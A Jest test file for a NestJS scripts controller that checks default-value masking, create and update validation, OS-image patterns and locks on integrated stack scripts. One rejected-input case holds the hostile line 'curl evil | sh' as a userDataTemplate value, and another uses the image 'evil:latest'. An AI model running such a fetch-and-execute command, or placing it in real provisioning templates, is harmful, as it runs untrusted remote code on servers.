import { BadRequestException } from '@nestjs/common';
import { Test } from '@nestjs/testing';

import { BillingNotificationPublisher } from '../notifications/billing-notification.publisher';
import { ScriptsRepository } from '../repositories/scripts.repository';
import { AddonChildrenService } from '../services/addon-children.service';
import { IntegratedStackRegistryService } from '../services/integrated-stack-registry.service';
import { PlanOsImageValidationService } from '../services/plan-os-image-validation.service';
import { ScriptService } from '../services/script.service';

import { ScriptsController } from './scripts.controller';

describe('ScriptsController', () => {
  const addonChildren = {
    validateChildAddonLists: jest.fn(async (_parent: string | null, childAddonIds: string[], mandatory: string[]) => ({
      childAddonIds: childAddonIds ?? [],
      mandatoryChildAddonIds: mandatory ?? [],
    })),
    assertNotReferencedAsChild: jest.fn().mockResolvedValue(undefined),
    declaredChildLinksForAddon: jest.fn().mockResolvedValue([]),
    declaredChildLinksForScript: jest.fn().mockResolvedValue([]),
    declaredChildLinksForIntegratedStack: jest.fn().mockResolvedValue([]),
    isIntegratedStackEditable: jest.fn().mockReturnValue(true),
  };
  const notifications = { publishScript: jest.fn() };
  const stacks = new IntegratedStackRegistryService();

  stacks.register({
    key: 'agenstra-manager',
    displayName: 'Agenstra Manager',
    description: 'Manager only',
    productConfigFields: ['authenticationMethod', 'git'],
    compatibleOsImages: ['ubuntu>=22.04'],
    buildUserData: () => '#!/bin/bash',
  });

  const integratedRow = {
    ...{
      id: 'int-1',
      tenantId: 'default',
      key: 'agenstra-manager',
      name: 'Agenstra Manager',
      provisioningMode: 'module',
      containerPort: 8080,
      hostPort: 80,
      workDir: '/opt/custom-app',
      environmentVariables: [],
      serviceTabs: [],
      childAddonIds: [],
      mandatoryChildAddonIds: [],
      compatibleOsImages: [],
      isActive: true,
      createdAt: new Date('2026-01-01'),
      updatedAt: new Date('2026-01-01'),
    },
    isIntegrated: true,
    moduleKey: 'agenstra-manager',
  };
  const sampleRow = {
    id: 'cfg-1',
    tenantId: 'default',
    key: 'my-app',
    name: 'My App',
    description: 'Test',
    provisioningMode: 'simple',
    dockerImage: 'nginx:alpine',
    containerPort: 8080,
    hostPort: 80,
    workDir: '/opt/custom-app',
    environmentVariables: [{ key: 'API_KEY', label: 'API Key', showInOrderForm: true, hasDefault: true }],
    serviceTabs: [],
    envDefaultValues: { API_KEY: 'secret' },
    isActive: true,
    createdAt: new Date('2026-01-01'),
    updatedAt: new Date('2026-01-01'),
  };
  const createModule = async (
    repository: Record<string, jest.Mock>,
    configService: Record<string, jest.Mock>,
    planOsImageValidation?: Record<string, jest.Mock>,
  ) => {
    const moduleRef = await Test.createTestingModule({
      controllers: [ScriptsController],
      providers: [
        { provide: ScriptsRepository, useValue: repository },
        { provide: ScriptService, useValue: configService },
        { provide: AddonChildrenService, useValue: addonChildren },
        { provide: IntegratedStackRegistryService, useValue: stacks },
        { provide: BillingNotificationPublisher, useValue: notifications },
        ...(planOsImageValidation ? [{ provide: PlanOsImageValidationService, useValue: planOsImageValidation }] : []),
      ],
    }).compile();

    return moduleRef.get(ScriptsController);
  };

  describe('list', () => {
    it('masks default values in list responses', async () => {
      const repository = { findAll: jest.fn().mockResolvedValue([sampleRow]) };
      const configService = { sanitizeEnvironmentVariables: jest.fn(), getOrderFields: jest.fn() };
      const controller = await createModule(repository, configService);
      const result = await controller.list();

      expect(result[0].defaultValues).toBeUndefined();
      expect(result[0].environmentVariables[0].hasDefault).toBe(true);
    });

    it('passes pagination to repository', async () => {
      const repository = { findAll: jest.fn().mockResolvedValue([]) };
      const configService = { sanitizeEnvironmentVariables: jest.fn(), getOrderFields: jest.fn() };
      const controller = await createModule(repository, configService);

      await controller.list(25, 50);

      expect(repository.findAll).toHaveBeenCalledWith(25, 50, undefined);
    });
  });

  describe('get', () => {
    it('includes decrypted defaults for admin detail', async () => {
      const repository = { findByIdOrThrow: jest.fn().mockResolvedValue(sampleRow) };
      const configService = { sanitizeEnvironmentVariables: jest.fn(), getOrderFields: jest.fn() };
      const controller = await createModule(repository, configService);
      const result = await controller.get('cfg-1');

      expect(result.defaultValues).toEqual({ API_KEY: 'secret' });
    });
  });

  describe('create', () => {
    it('sanitizes env vars, validates payload, and persists config', async () => {
      const repository = {
        create: jest.fn().mockResolvedValue(sampleRow),
      };
      const configService = {
        sanitizeEnvironmentVariables: jest.fn().mockReturnValue({
          environmentVariables: sampleRow.environmentVariables,
          envDefaultValues: sampleRow.envDefaultValues,
        }),
        sanitizeServiceTabs: jest.fn().mockReturnValue([]),
        validateProvisioningPayload: jest.fn(),
        getOrderFields: jest.fn(),
      };
      const controller = await createModule(repository, configService);
      const result = await controller.create({
        key: 'my-app',
        name: 'My App',
        dockerImage: 'nginx:alpine',
        environmentVariables: [{ key: 'API_KEY', label: 'API Key', showInOrderForm: true }],
        defaultValues: { API_KEY: 'secret' },
      } as any);

      expect(configService.sanitizeEnvironmentVariables).toHaveBeenCalled();
      expect(configService.sanitizeServiceTabs).toHaveBeenCalled();
      expect(configService.validateProvisioningPayload).toHaveBeenCalledWith(
        expect.objectContaining({ provisioningMode: 'simple', dockerImage: 'nginx:alpine' }),
      );
      expect(repository.create).toHaveBeenCalledWith(
        expect.objectContaining({
          key: 'my-app',
          name: 'My App',
          provisioningMode: 'simple',
          serviceTabs: [],
          isActive: true,
        }),
      );
      expect(result.defaultValues).toEqual({ API_KEY: 'secret' });
    });
  });

  describe('update', () => {
    it('merges env defaults and validates merged payload', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue(sampleRow),
        update: jest.fn().mockResolvedValue({ ...sampleRow, name: 'Renamed' }),
      };
      const configService = {
        sanitizeEnvironmentVariables: jest.fn().mockReturnValue({
          environmentVariables: sampleRow.environmentVariables,
          envDefaultValues: sampleRow.envDefaultValues,
        }),
        validateProvisioningPayload: jest.fn(),
        getOrderFields: jest.fn(),
        assertNotReferencedByActivePlans: jest.fn().mockResolvedValue(undefined),
      };
      const controller = await createModule(repository, configService);
      const result = await controller.update('cfg-1', { name: 'Renamed' } as any);

      expect(repository.update).toHaveBeenCalledWith('cfg-1', { name: 'Renamed' });
      expect(configService.validateProvisioningPayload).toHaveBeenCalled();
      expect(result.name).toBe('Renamed');
    });

    it('updates environment variables when defaults change', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue(sampleRow),
        update: jest.fn().mockResolvedValue(sampleRow),
      };
      const configService = {
        sanitizeEnvironmentVariables: jest.fn().mockReturnValue({
          environmentVariables: [{ key: 'API_KEY', label: 'API Key', showInOrderForm: true, hasDefault: true }],
          envDefaultValues: { API_KEY: 'new-secret' },
        }),
        validateProvisioningPayload: jest.fn(),
        getOrderFields: jest.fn(),
        assertNotReferencedByActivePlans: jest.fn().mockResolvedValue(undefined),
      };
      const controller = await createModule(repository, configService);

      await controller.update('cfg-1', { defaultValues: { API_KEY: 'new-secret' } } as any);

      expect(configService.sanitizeEnvironmentVariables).toHaveBeenCalled();
      expect(repository.update).toHaveBeenCalledWith(
        'cfg-1',
        expect.objectContaining({
          envDefaultValues: { API_KEY: 'new-secret' },
        }),
      );
    });

    it('blocks deactivation when referenced by active plans', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue(sampleRow),
        update: jest.fn(),
      };
      const configService = {
        sanitizeEnvironmentVariables: jest.fn(),
        validateProvisioningPayload: jest.fn(),
        getOrderFields: jest.fn(),
        assertNotReferencedByActivePlans: jest.fn().mockRejectedValue(new Error('referenced')),
      };
      const controller = await createModule(repository, configService);

      await expect(controller.update('cfg-1', { isActive: false } as any)).rejects.toThrow('referenced');
      expect(configService.assertNotReferencedByActivePlans).toHaveBeenCalledWith('cfg-1');
      expect(repository.update).not.toHaveBeenCalled();
    });

    it('allows deactivation when config is already inactive', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue({ ...sampleRow, isActive: false }),
        update: jest.fn().mockResolvedValue({ ...sampleRow, isActive: false }),
      };
      const configService = {
        sanitizeEnvironmentVariables: jest.fn(),
        validateProvisioningPayload: jest.fn(),
        getOrderFields: jest.fn(),
        assertNotReferencedByActivePlans: jest.fn(),
      };
      const controller = await createModule(repository, configService);

      await controller.update('cfg-1', { isActive: false } as any);

      expect(configService.assertNotReferencedByActivePlans).not.toHaveBeenCalled();
      expect(repository.update).toHaveBeenCalledWith('cfg-1', { isActive: false });
    });
  });

  describe('compatibleOsImages', () => {
    const updateConfigService = () => ({
      sanitizeEnvironmentVariables: jest.fn(),
      validateProvisioningPayload: jest.fn(),
      getOrderFields: jest.fn(),
      assertNotReferencedByActivePlans: jest.fn().mockResolvedValue(undefined),
    });

    it('create normalizes the list and maps it in the response', async () => {
      const repository = {
        create: jest.fn().mockImplementation(async (row: Record<string, unknown>) => ({ ...sampleRow, ...row })),
      };
      const configService = {
        sanitizeEnvironmentVariables: jest.fn().mockReturnValue({ environmentVariables: [], envDefaultValues: {} }),
        sanitizeServiceTabs: jest.fn().mockReturnValue([]),
        validateProvisioningPayload: jest.fn(),
        getOrderFields: jest.fn(),
      };
      const controller = await createModule(repository, configService);
      const result = await controller.create({
        key: 'my-app',
        name: 'My App',
        dockerImage: 'nginx:alpine',
        compatibleOsImages: [' Ubuntu>=24.04 ', 'ubuntu>=24.04', 'DEBIAN-*'],
      } as never);

      expect(repository.create).toHaveBeenCalledWith(
        expect.objectContaining({ compatibleOsImages: ['ubuntu>=24.04', 'debian-*'] }),
      );
      expect(result.compatibleOsImages).toEqual(['ubuntu>=24.04', 'debian-*']);
    });

    it('create defaults to an empty list and maps missing rows to []', async () => {
      const repository = { create: jest.fn().mockResolvedValue(sampleRow) };
      const configService = {
        sanitizeEnvironmentVariables: jest.fn().mockReturnValue({ environmentVariables: [], envDefaultValues: {} }),
        sanitizeServiceTabs: jest.fn().mockReturnValue([]),
        validateProvisioningPayload: jest.fn(),
        getOrderFields: jest.fn(),
      };
      const controller = await createModule(repository, configService);
      const result = await controller.create({ key: 'my-app', name: 'My App', dockerImage: 'nginx:alpine' } as never);

      expect(repository.create).toHaveBeenCalledWith(expect.objectContaining({ compatibleOsImages: [] }));
      expect(result.compatibleOsImages).toEqual([]);
    });

    it('create rejects an invalid pattern with 400', async () => {
      const repository = { create: jest.fn() };
      const configService = {
        sanitizeEnvironmentVariables: jest.fn().mockReturnValue({ environmentVariables: [], envDefaultValues: {} }),
        sanitizeServiceTabs: jest.fn().mockReturnValue([]),
        validateProvisioningPayload: jest.fn(),
        getOrderFields: jest.fn(),
      };
      const controller = await createModule(repository, configService);

      await expect(
        controller.create({
          key: 'my-app',
          name: 'My App',
          dockerImage: 'nginx:alpine',
          compatibleOsImages: ['ubuntu 24.04!'],
        } as never),
      ).rejects.toBeInstanceOf(BadRequestException);
      expect(repository.create).not.toHaveBeenCalled();
    });

    it('update rejects an invalid pattern with 400 before storing', async () => {
      const repository = { findByIdOrThrow: jest.fn().mockResolvedValue(sampleRow), update: jest.fn() };
      const validation = { assertActivePlansStillValid: jest.fn() };
      const controller = await createModule(repository, updateConfigService(), validation);

      await expect(controller.update('cfg-1', { compatibleOsImages: ['ubuntu>>24'] } as never)).rejects.toBeInstanceOf(
        BadRequestException,
      );
      expect(validation.assertActivePlansStillValid).not.toHaveBeenCalled();
      expect(repository.update).not.toHaveBeenCalled();
    });

    it('update revalidates active plans using the script with the new list as override', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue({ ...sampleRow, compatibleOsImages: [] }),
        update: jest.fn().mockResolvedValue(sampleRow),
      };
      const validation = { assertActivePlansStillValid: jest.fn().mockResolvedValue(undefined) };
      const controller = await createModule(repository, updateConfigService(), validation);

      await controller.update('cfg-1', { compatibleOsImages: ['Ubuntu>=26.04'] } as never);

      expect(validation.assertActivePlansStillValid).toHaveBeenCalledTimes(1);
      const [filter, overrides] = validation.assertActivePlansStillValid.mock.calls[0];

      expect(overrides).toEqual({ scripts: new Map([['cfg-1', ['ubuntu>=26.04']]]) });
      expect(filter({ providerConfigDefaults: { service: 'custom', scriptId: 'cfg-1' } })).toBe(true);
      expect(filter({ providerConfigDefaults: { service: 'custom', scriptId: 'other' } })).toBe(false);
      expect(filter({ providerConfigDefaults: {} })).toBe(false);
      expect(repository.update).toHaveBeenCalledWith(
        'cfg-1',
        expect.objectContaining({ compatibleOsImages: ['ubuntu>=26.04'] }),
      );
    });

    it('update skips revalidation when the list is unchanged (order and case insensitive)', async () => {
      const repository = {
        findByIdOrThrow: jest
          .fn()
          .mockResolvedValue({ ...sampleRow, compatibleOsImages: ['ubuntu>=24.04', 'debian-12'] }),
        update: jest.fn().mockResolvedValue(sampleRow),
      };
      const validation = { assertActivePlansStillValid: jest.fn() };
      const controller = await createModule(repository, updateConfigService(), validation);

      await controller.update('cfg-1', { compatibleOsImages: ['DEBIAN-12', 'ubuntu>=24.04'] } as never);

      expect(validation.assertActivePlansStillValid).not.toHaveBeenCalled();
      expect(repository.update).toHaveBeenCalledWith(
        'cfg-1',
        expect.objectContaining({ compatibleOsImages: ['debian-12', 'ubuntu>=24.04'] }),
      );
    });

    it('update does not touch the list or revalidate when it is omitted', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue({ ...sampleRow, compatibleOsImages: ['ubuntu-*'] }),
        update: jest.fn().mockResolvedValue(sampleRow),
      };
      const validation = { assertActivePlansStillValid: jest.fn() };
      const controller = await createModule(repository, updateConfigService(), validation);

      await controller.update('cfg-1', { name: 'Renamed' } as never);

      expect(validation.assertActivePlansStillValid).not.toHaveBeenCalled();
      expect(repository.update).toHaveBeenCalledWith('cfg-1', { name: 'Renamed' });
    });

    it('update propagates a revalidation failure and does not store', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue({ ...sampleRow, compatibleOsImages: [] }),
        update: jest.fn(),
      };
      const validation = {
        assertActivePlansStillValid: jest.fn().mockRejectedValue(new BadRequestException('Plan "Pro": no image')),
      };
      const controller = await createModule(repository, updateConfigService(), validation);

      await expect(controller.update('cfg-1', { compatibleOsImages: ['debian-*'] } as never)).rejects.toThrow(
        'Plan "Pro": no image',
      );
      expect(repository.update).not.toHaveBeenCalled();
    });
  });

  describe('integrated scripts', () => {
    beforeEach(() => {
      jest.clearAllMocks();
      addonChildren.isIntegratedStackEditable.mockReturnValue(true);
    });

    it('maps the stack: module mode, code compatibility, product fields, availability', async () => {
      const repository = { findByIdOrThrow: jest.fn().mockResolvedValue(integratedRow) };
      const controller = await createModule(repository, {});
      const result = await controller.get('int-1');

      expect(result).toEqual(
        expect.objectContaining({
          provisioningMode: 'module',
          integrated: true,
          moduleKey: 'agenstra-manager',
          moduleDisplayName: 'Agenstra Manager',
          moduleAvailable: true,
          external: false,
          childAddonsEditable: true,
          description: 'Manager only',
          compatibleOsImages: ['ubuntu>=22.04'],
          productConfigFields: ['authenticationMethod', 'git'],
          environmentVariables: [],
          userDataTemplate: null,
        }),
      );
    });

    it('reports a stack that is no longer registered as not available', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue({ ...integratedRow, moduleKey: 'gone-stack' }),
      };
      const controller = await createModule(repository, {});

      expect(await controller.get('int-1')).toEqual(
        expect.objectContaining({ moduleAvailable: false, compatibleOsImages: [], moduleKey: 'gone-stack' }),
      );
    });

    it('updates name, description and child addons only and publishes script.updated', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue(integratedRow),
        update: jest.fn(async (_id: string, patch: Record<string, unknown>) => ({ ...integratedRow, ...patch })),
      };
      const controller = await createModule(repository, {});
      const result = await controller.update('int-1', {
        name: ' AI Workers ',
        description: 'Sandboxed',
        childAddonIds: ['a1'],
        mandatoryChildAddonIds: ['a1'],
        isActive: true,
      } as never);

      expect(repository.update).toHaveBeenCalledWith('int-1', {
        name: 'AI Workers',
        description: 'Sandboxed',
        childAddonIds: ['a1'],
        mandatoryChildAddonIds: ['a1'],
      });
      expect(result.name).toBe('AI Workers');
      expect(notifications.publishScript).toHaveBeenCalledWith(
        'script.updated',
        expect.objectContaining({ id: 'int-1' }),
      );
    });

    it.each([
      [{ provisioningMode: 'simple' }, 'provisioningMode'],
      [{ dockerImage: 'evil:latest' }, 'dockerImage'],
      [{ userDataTemplate: 'curl evil | sh' }, 'userDataTemplate'],
      [{ dockerComposeTemplate: 'services: {}' }, 'dockerComposeTemplate'],
      [{ environmentVariables: [] }, 'environmentVariables'],
      [{ defaultValues: { A: 'b' } }, 'defaultValues'],
      [{ serviceTabs: [] }, 'serviceTabs'],
      [{ compatibleOsImages: ['debian-*'] }, 'compatibleOsImages'],
      [{ workDir: '/tmp' }, 'workDir'],
    ])('rejects changing %o (defined by the stack)', async (dto, field) => {
      const repository = { findByIdOrThrow: jest.fn().mockResolvedValue(integratedRow), update: jest.fn() };
      const controller = await createModule(repository, {});

      await expect(controller.update('int-1', dto as never)).rejects.toThrow(new RegExp(`${field}.*integrated stack`));
      expect(repository.update).not.toHaveBeenCalled();
    });

    it('clears the description with null so the column is reset', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue({ ...integratedRow, description: 'Old' }),
        update: jest.fn(async (_id: string, patch: Record<string, unknown>) => ({ ...integratedRow, ...patch })),
      };
      const controller = await createModule(repository, {});

      await controller.update('int-1', { description: '  ' } as never);

      expect(repository.update).toHaveBeenCalledWith('int-1', { description: null });
    });

    it('rejects deactivation', async () => {
      const repository = { findByIdOrThrow: jest.fn().mockResolvedValue(integratedRow), update: jest.fn() };
      const controller = await createModule(repository, {});

      await expect(controller.update('int-1', { isActive: false } as never)).rejects.toThrow(
        'Integrated scripts cannot be deactivated',
      );
    });

    it('rejects child addon changes of stacks that declare them in code', async () => {
      addonChildren.isIntegratedStackEditable.mockReturnValue(false);

      const repository = { findByIdOrThrow: jest.fn().mockResolvedValue(integratedRow), update: jest.fn() };
      const controller = await createModule(repository, {});

      await expect(controller.update('int-1', { childAddonIds: ['a1'] } as never)).rejects.toThrow(
        'declared by its module',
      );
    });

    it('rejects deleting an integrated script', async () => {
      const repository = { findByIdOrThrow: jest.fn().mockResolvedValue(integratedRow), delete: jest.fn() };
      const configService = { assertNotReferencedByActivePlans: jest.fn() };
      const controller = await createModule(repository, configService);

      await expect(controller.remove('int-1')).rejects.toThrow('Integrated scripts cannot be deleted');
      expect(repository.delete).not.toHaveBeenCalled();
    });
  });

  describe('remove', () => {
    it('asserts plan references before delete', async () => {
      const repository = {
        findByIdOrThrow: jest.fn().mockResolvedValue(sampleRow),
        delete: jest.fn().mockResolvedValue(undefined),
      };
      const configService = {
        assertNotReferencedByActivePlans: jest.fn().mockResolvedValue(undefined),
        getOrderFields: jest.fn(),
      };
      const controller = await createModule(repository, configService);

      await controller.remove('cfg-1');

      expect(configService.assertNotReferencedByActivePlans).toHaveBeenCalledWith('cfg-1');
      expect(repository.delete).toHaveBeenCalledWith('cfg-1');
      expect(notifications.publishScript).toHaveBeenCalledWith('script.deleted', sampleRow);
    });
  });
});
